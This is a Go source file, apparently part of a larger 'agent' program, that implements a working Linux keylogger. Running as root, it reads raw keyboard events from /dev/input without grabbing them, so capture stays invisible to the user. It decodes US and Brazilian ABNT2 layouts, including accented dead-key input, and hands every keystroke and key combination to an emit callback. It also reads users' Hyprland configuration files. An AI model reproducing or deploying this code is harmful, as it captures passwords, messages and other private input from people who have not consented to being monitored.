//go:build linux

// language: Go, file: agent/internal/keylog/keylog_linux.go
// Captura via evdev. O agente roda como root e lê /dev/input/event* sem
// EVIOCGRAB: os eventos continuam chegando ao compositor (X11/Wayland) e nós
// apenas observamos uma cópia. Funciona com Hyprland/Wayland porque a camada
// evdev é anterior ao compositor.
package keylog

import (
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"
	"unicode"
	"unsafe"

	"golang.org/x/sys/unix"
)

const (
	evKey = 1

	keyEsc        = 1
	key1          = 2
	key0          = 11
	keyMinus      = 12
	keyEqual      = 13
	keyBackspace  = 14
	keyTab        = 15
	keyQ          = 16
	keyP          = 25
	keyLeftBrace  = 26
	keyRightBrace = 27
	keyEnter      = 28
	keyLeftCtrl   = 29
	keyA          = 30
	keyL          = 38
	keySemicolon  = 39
	keyApostrophe = 40
	keyGrave      = 41
	keyLeftShift  = 42
	keyBackslash  = 43
	keyZ          = 44
	keyM          = 50
	keyComma      = 51
	keyDot        = 52
	keySlash      = 53
	keyRightShift = 54
	keyKpAsterisk = 55
	keyLeftAlt    = 56
	keySpace      = 57
	keyCapsLock   = 58
	keyF1         = 59
	keyF10        = 68
	keyNumLock    = 69
	keyScrollLock = 70
	keyKp7        = 71
	keyKp8        = 72
	keyKp9        = 73
	keyKpMinus    = 74
	keyKp4        = 75
	keyKp5        = 76
	keyKp6        = 77
	keyKpPlus     = 78
	keyKp1        = 79
	keyKp2        = 80
	keyKp3        = 81
	keyKp0        = 82
	keyKpDot      = 83
	key102nd      = 86
	keyF11        = 87
	keyF12        = 88
	keyAB11       = 89
	keyKpEnter    = 96
	keyRightCtrl  = 97
	keyKpSlash    = 98
	keySysRq      = 99
	keyRightAlt   = 100
	keyHome       = 102
	keyUp         = 103
	keyPageUp     = 104
	keyLeft       = 105
	keyRight      = 106
	keyEnd        = 107
	keyDown       = 108
	keyPageDown   = 109
	keyInsert     = 110
	keyDelete     = 111
	keyPause      = 119
	keyLeftMeta   = 125
	keyRightMeta  = 126
)

var letterByCode = map[uint16]rune{
	keyQ: 'q', 17: 'w', 18: 'e', 19: 'r', 20: 't', 21: 'y', 22: 'u', 23: 'i', 24: 'o', keyP: 'p',
	keyA: 'a', 31: 's', 32: 'd', 33: 'f', 34: 'g', 35: 'h', 36: 'j', 37: 'k', keyL: 'l',
	keyZ: 'z', 45: 'x', 46: 'c', 47: 'v', 48: 'b', 49: 'n', keyM: 'm',
}

var numUS = map[uint16][2]rune{
	2: {'1', '!'}, 3: {'2', '@'}, 4: {'3', '#'}, 5: {'4', '$'}, 6: {'5', '%'},
	7: {'6', '^'}, 8: {'7', '&'}, 9: {'8', '*'}, 10: {'9', '('}, key0: {'0', ')'},
}

// ABNT2: shift+6 é ¨ (dead_diaeresis). O resto dos números coincide com US.
var numBR = map[uint16][2]rune{
	2: {'1', '!'}, 3: {'2', '@'}, 4: {'3', '#'}, 5: {'4', '$'}, 6: {'5', '%'},
	7: {'6', '¨'}, 8: {'7', '&'}, 9: {'8', '*'}, 10: {'9', '('}, key0: {'0', ')'},
}

var punctUS = map[uint16][2]rune{
	keyMinus: {'-', '_'}, keyEqual: {'=', '+'},
	keyLeftBrace: {'[', '{'}, keyRightBrace: {']', '}'}, keyBackslash: {'\\', '|'}, key102nd: {'\\', '|'},
	keySemicolon: {';', ':'}, keyApostrophe: {'\'', '"'}, keyGrave: {'`', '~'},
	keyComma: {',', '<'}, keyDot: {'.', '>'}, keySlash: {'/', '?'}, keyAB11: {'\\', '|'},
}

// ABNT2 mapeado a partir de /usr/share/X11/xkb/symbols/br(abnt2):
// AD11=´/`, AC10=ç/Ç, AC11=~/^, BKSL=] / }, LSGT=\ / |, AB10=; / :, AB11=/ / ?.
var punctBR = map[uint16][2]rune{
	keyMinus: {'-', '_'}, keyEqual: {'=', '+'},
	keyLeftBrace: {'´', '`'}, keyRightBrace: {'[', '{'}, keyBackslash: {']', '}'}, key102nd: {'\\', '|'},
	keySemicolon: {'ç', 'Ç'}, keyApostrophe: {'~', '^'}, keyGrave: {'\'', '"'},
	keyComma: {',', '<'}, keyDot: {'.', '>'}, keySlash: {';', ':'}, keyAB11: {'/', '?'},
}

type keyState struct {
	mu          sync.Mutex
	layout      string
	shift       bool
	caps        bool
	ctrl        bool
	alt         bool
	meta        bool
	pendingDead rune
}

type linuxCapture struct {
	layout string
	emit   func(string)
	st     *keyState
	stop   chan struct{}
	done   chan struct{}
	once   sync.Once
	mu     sync.Mutex
	devs   map[string]bool
}

func newCapture(layout string) capture {
	l := detectLayout(layout)
	return &linuxCapture{
		layout: l,
		st:     &keyState{layout: l},
		stop:   make(chan struct{}),
		done:   make(chan struct{}),
		devs:   map[string]bool{},
	}
}

func (c *linuxCapture) Start(emit func(string)) error {
	c.emit = emit
	if err := c.scan(); err != nil {
		return err
	}
	go c.rescan()
	return nil
}

func (c *linuxCapture) Close() {
	c.once.Do(func() {
		close(c.stop)
		close(c.done)
	})
}

func (c *linuxCapture) Done() <-chan struct{} { return c.done }

func (c *linuxCapture) rescan() {
	t := time.NewTicker(5 * time.Second)
	defer t.Stop()
	for {
		select {
		case <-c.stop:
			return
		case <-t.C:
			_ = c.scan()
		}
	}
}

// scan devolve erro só quando nenhum teclado pôde ser aberto. Depois do start,
// falhas de rescan são ignoradas (o teclado pode reaparecer).
func (c *linuxCapture) scan() error {
	paths, _ := filepath.Glob("/dev/input/event*")
	opened, denied := 0, 0
	for _, p := range paths {
		c.mu.Lock()
		seen := c.devs[p]
		c.mu.Unlock()
		if seen {
			opened++
			continue
		}
		ok, err := c.openKeyboard(p)
		if err != nil {
			if errors.Is(err, unix.EACCES) || errors.Is(err, unix.EPERM) {
				denied++
			}
			continue
		}
		if ok {
			opened++
		}
	}
	if opened == 0 {
		if denied > 0 {
			return errors.New("sem permissão para ler /dev/input (rode o agente como root)")
		}
		return errors.New("nenhum teclado encontrado em /dev/input")
	}
	return nil
}

func (c *linuxCapture) openKeyboard(path string) (bool, error) {
	fd, err := unix.Open(path, unix.O_RDONLY|unix.O_NONBLOCK, 0)
	if err != nil {
		return false, err
	}
	var evbits [8]byte
	if err := ioctl(fd, eviocgbit(0, len(evbits)), unsafe.Pointer(&evbits[0])); err != nil {
		unix.Close(fd)
		return false, err
	}
	if evbits[evKey/8]&(1<<(evKey%8)) == 0 {
		unix.Close(fd)
		return false, nil
	}
	var keybits [96]byte
	if err := ioctl(fd, eviocgbit(evKey, len(keybits)), unsafe.Pointer(&keybits[0])); err != nil {
		unix.Close(fd)
		return false, err
	}
	if !hasBit(keybits[:], keyA) || !hasBit(keybits[:], keyZ) ||
		!hasBit(keybits[:], keySpace) || !hasBit(keybits[:], keyEnter) {
		unix.Close(fd)
		return false, nil
	}
	c.mu.Lock()
	if c.devs[path] {
		c.mu.Unlock()
		unix.Close(fd)
		return true, nil
	}
	c.devs[path] = true
	c.mu.Unlock()
	go c.readLoop(fd, path)
	return true, nil
}

func (c *linuxCapture) readLoop(fd int, path string) {
	defer func() {
		unix.Close(fd)
		c.mu.Lock()
		delete(c.devs, path)
		c.mu.Unlock()
	}()
	pfd := []unix.PollFd{{Fd: int32(fd), Events: unix.POLLIN}}
	buf := make([]byte, 24*64)
	for {
		select {
		case <-c.stop:
			return
		default:
		}
		n, err := unix.Poll(pfd, 500)
		if err != nil {
			if err == unix.EINTR {
				continue
			}
			return
		}
		if n == 0 {
			continue
		}
		rn, err := unix.Read(fd, buf)
		if err != nil {
			if err == unix.EAGAIN {
				continue
			}
			return
		}
		for i := 0; i+24 <= rn; i += 24 {
			typ := binary.LittleEndian.Uint16(buf[i+16:])
			code := binary.LittleEndian.Uint16(buf[i+18:])
			val := int32(binary.LittleEndian.Uint32(buf[i+20:]))
			if typ == evKey {
				c.handleKey(code, val)
			}
		}
	}
}

func (c *linuxCapture) handleKey(code uint16, value int32) {
	st := c.st
	st.mu.Lock()
	defer st.mu.Unlock()

	switch code {
	case keyLeftShift, keyRightShift:
		st.shift = value != 0
		return
	case keyLeftCtrl, keyRightCtrl:
		st.ctrl = value != 0
		return
	case keyLeftAlt, keyRightAlt:
		st.alt = value != 0
		return
	case keyLeftMeta, keyRightMeta:
		st.meta = value != 0
		return
	case keyCapsLock:
		if value == 1 {
			st.caps = !st.caps
		}
		return
	case keyNumLock, keyScrollLock:
		return
	}
	if value == 0 {
		return
	}
	if st.ctrl || st.alt || st.meta {
		c.flushDead()
		c.emit(st.combo(code))
		return
	}

	ch, ok := st.char(code)
	if !ok {
		c.flushDead()
		if s, ok := specialName(code); ok {
			c.emit(s)
		}
		return
	}
	if dead, ok := st.deadKey(code); ok {
		c.flushDead()
		st.pendingDead = dead
		return
	}
	if st.pendingDead != 0 {
		if out, ok := compose(st.pendingDead, ch); ok {
			c.emit(string(out))
			st.pendingDead = 0
			return
		}
		c.flushDead()
	}
	c.emit(string(ch))
}

func (c *linuxCapture) flushDead() {
	if c.st.pendingDead != 0 {
		c.emit(string(c.st.pendingDead))
		c.st.pendingDead = 0
	}
}

func (st *keyState) char(code uint16) (rune, bool) {
	if r, ok := letterByCode[code]; ok {
		if st.shift != st.caps {
			r = unicode.ToUpper(r)
		}
		return r, true
	}
	var m map[uint16][2]rune
	if st.layout == "br" {
		m = punctBR
		if code >= key1 && code <= key0 {
			m = numBR
		}
	} else {
		m = punctUS
		if code >= key1 && code <= key0 {
			m = numUS
		}
	}
	if p, ok := m[code]; ok {
		if st.shift {
			return p[1], true
		}
		return p[0], true
	}
	if code == keySpace {
		return ' ', true
	}
	return 0, false
}

func (st *keyState) deadKey(code uint16) (rune, bool) {
	if st.layout != "br" {
		return 0, false
	}
	switch code {
	case keyLeftBrace:
		if st.shift {
			return '`', true
		}
		return '´', true
	case keyApostrophe:
		if st.shift {
			return '^', true
		}
		return '~', true
	case 7:
		if st.shift {
			return '¨', true
		}
	}
	return 0, false
}

func (st *keyState) combo(code uint16) string {
	var parts []string
	if st.ctrl {
		parts = append(parts, "Ctrl")
	}
	if st.alt {
		parts = append(parts, "Alt")
	}
	if st.shift {
		parts = append(parts, "Shift")
	}
	if st.meta {
		parts = append(parts, "Meta")
	}
	name := keyName(code)
	if name == "" {
		name = fmt.Sprintf("%d", code)
	}
	parts = append(parts, name)
	return "[" + strings.Join(parts, "+") + "]"
}

func compose(dead, base rune) (rune, bool) {
	low := unicode.ToLower(base)
	var out rune
	switch dead {
	case '´':
		switch low {
		case 'a':
			out = 'á'
		case 'e':
			out = 'é'
		case 'i':
			out = 'í'
		case 'o':
			out = 'ó'
		case 'u':
			out = 'ú'
		}
	case '`':
		switch low {
		case 'a':
			out = 'à'
		case 'e':
			out = 'è'
		case 'i':
			out = 'ì'
		case 'o':
			out = 'ò'
		case 'u':
			out = 'ù'
		}
	case '~':
		switch low {
		case 'a':
			out = 'ã'
		case 'o':
			out = 'õ'
		case 'n':
			out = 'ñ'
		}
	case '^':
		switch low {
		case 'a':
			out = 'â'
		case 'e':
			out = 'ê'
		case 'i':
			out = 'î'
		case 'o':
			out = 'ô'
		case 'u':
			out = 'û'
		}
	case '¨':
		switch low {
		case 'a':
			out = 'ä'
		case 'e':
			out = 'ë'
		case 'i':
			out = 'ï'
		case 'o':
			out = 'ö'
		case 'u':
			out = 'ü'
		}
	}
	if out == 0 {
		return 0, false
	}
	if unicode.IsUpper(base) {
		out = unicode.ToUpper(out)
	}
	return out, true
}

func keyName(code uint16) string {
	if r, ok := letterByCode[code]; ok {
		return strings.ToUpper(string(r))
	}
	if d, ok := digitName(code); ok {
		return string(d)
	}
	if p, ok := punctUS[code]; ok {
		return string(p[0])
	}
	if d, ok := keypadDigit(code); ok {
		return string(d)
	}
	if n, ok := specialKeyName(code); ok {
		return n
	}
	return ""
}

func specialName(code uint16) (string, bool) {
	if d, ok := keypadDigit(code); ok {
		return string(d), true
	}
	switch code {
	case keyEnter, keyKpEnter:
		return "\n", true
	case keyTab:
		return "\t", true
	}
	if n, ok := specialKeyName(code); ok {
		return "[" + n + "]", true
	}
	return "", false
}

func specialKeyName(code uint16) (string, bool) {
	switch code {
	case keyEsc:
		return "Esc", true
	case keyBackspace:
		return "Backspace", true
	case keyTab:
		return "Tab", true
	case keyEnter, keyKpEnter:
		return "Enter", true
	case keyDelete:
		return "Del", true
	case keyInsert:
		return "Insert", true
	case keyHome:
		return "Home", true
	case keyEnd:
		return "End", true
	case keyPageUp:
		return "PageUp", true
	case keyPageDown:
		return "PageDown", true
	case keyUp:
		return "Up", true
	case keyDown:
		return "Down", true
	case keyLeft:
		return "Left", true
	case keyRight:
		return "Right", true
	case keySpace:
		return "Space", true
	case keyKpAsterisk:
		return "*", true
	case keyKpSlash:
		return "/", true
	case keyKpMinus:
		return "-", true
	case keyKpPlus:
		return "+", true
	case keyKpDot:
		return ".", true
	case keySysRq:
		return "PrintScreen", true
	case keyPause:
		return "Pause", true
	}
	if code >= keyF1 && code <= keyF10 {
		return fmt.Sprintf("F%d", code-keyF1+1), true
	}
	if code == keyF11 {
		return "F11", true
	}
	if code == keyF12 {
		return "F12", true
	}
	return "", false
}

func digitName(code uint16) (rune, bool) {
	switch code {
	case 2:
		return '1', true
	case 3:
		return '2', true
	case 4:
		return '3', true
	case 5:
		return '4', true
	case 6:
		return '5', true
	case 7:
		return '6', true
	case 8:
		return '7', true
	case 9:
		return '8', true
	case 10:
		return '9', true
	case key0:
		return '0', true
	}
	return 0, false
}

func keypadDigit(code uint16) (rune, bool) {
	switch code {
	case keyKp7:
		return '7', true
	case keyKp8:
		return '8', true
	case keyKp9:
		return '9', true
	case keyKp4:
		return '4', true
	case keyKp5:
		return '5', true
	case keyKp6:
		return '6', true
	case keyKp1:
		return '1', true
	case keyKp2:
		return '2', true
	case keyKp3:
		return '3', true
	case keyKp0:
		return '0', true
	}
	return 0, false
}

func hasBit(bits []byte, code uint16) bool {
	i := int(code) / 8
	if i >= len(bits) {
		return false
	}
	return bits[i]&(1<<(code%8)) != 0
}

func ioctl(fd int, req uintptr, arg unsafe.Pointer) error {
	_, _, errno := unix.Syscall(unix.SYS_IOCTL, uintptr(fd), req, uintptr(arg))
	if errno != 0 {
		return errno
	}
	return nil
}

func eviocgbit(ev uintptr, n int) uintptr {
	return uintptr(2)<<30 | (uintptr(n)&0x3fff)<<16 | uintptr('E')<<8 | (0x20 + ev)
}

func detectLayout(explicit string) string {
	s := strings.ToLower(strings.TrimSpace(explicit))
	switch s {
	case "br", "abnt2", "pt", "pt-br", "pt_br":
		return "br"
	case "us", "en":
		return "us"
	}
	if b, err := os.ReadFile("/etc/default/keyboard"); err == nil {
		for _, line := range strings.Split(string(b), "\n") {
			if strings.HasPrefix(line, "XKBLAYOUT=") {
				v := strings.ToLower(strings.Trim(strings.TrimPrefix(line, "XKBLAYOUT="), `"' `))
				if strings.Contains(v, "br") {
					return "br"
				}
				if v != "" {
					return "us"
				}
			}
		}
	}
	if b, err := os.ReadFile("/etc/vconsole.conf"); err == nil {
		v := strings.ToLower(string(b))
		if strings.Contains(v, "br") {
			return "br"
		}
	}
	for _, p := range []string{"/etc/locale.conf", "/etc/default/locale"} {
		if b, err := os.ReadFile(p); err == nil {
			if strings.Contains(strings.ToLower(string(b)), "pt_br") {
				return "br"
			}
		}
	}
	// Hyprland: kb_layout fica no config do usuário, não no keymap do console.
	hypr, _ := filepath.Glob("/home/*/.config/hypr/hyprland.conf")
	hypr = append(hypr, "/root/.config/hypr/hyprland.conf")
	for _, p := range hypr {
		b, err := os.ReadFile(p)
		if err != nil {
			continue
		}
		for _, line := range strings.Split(string(b), "\n") {
			line = strings.ToLower(strings.TrimSpace(line))
			if strings.HasPrefix(line, "kb_layout") {
				if strings.Contains(line, "br") {
					return "br"
				}
				if strings.Contains(line, "us") {
					return "us"
				}
			}
		}
	}
	return "us"
}

func RunHelper([]string) error {
	return errors.New("keylog-helper não é usado no Linux")
}
